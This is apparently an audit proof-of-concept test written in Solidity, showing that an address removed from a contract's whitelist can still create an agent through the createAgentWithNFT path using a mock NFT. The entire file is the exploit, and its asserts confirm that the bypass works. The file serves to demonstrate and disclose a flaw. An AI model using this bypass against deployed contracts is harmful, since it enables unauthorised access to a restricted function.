// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_201_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        address attacker = vm.addr(0xA11CE);
        _attacker(attacker);
        _impact("token_decimals", 18);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 1;
        nft.mint(attacker, tokenId);

        // Demonstrate that whitelist removal does not close the NFT creation path.
        blueprint.addWhitelistAddress(attacker);
        blueprint.deleteWhitelistAddress(attacker);
        assertFalse(blueprint.isWhitelistUser(attacker), "attacker still whitelisted");

        bytes32 pid = keccak256("attacker-project");
        string memory proposal = "proposal";
        string memory serverURL = "https://app.crestal.network";

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid,
            proposal,
            address(0),
            serverURL,
            tokenId
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");
        assertTrue(
            blueprint.getLatestDeploymentRequestID(attacker) != bytes32(0),
            "agent not created for non-whitelisted attacker"
        );
    }
}
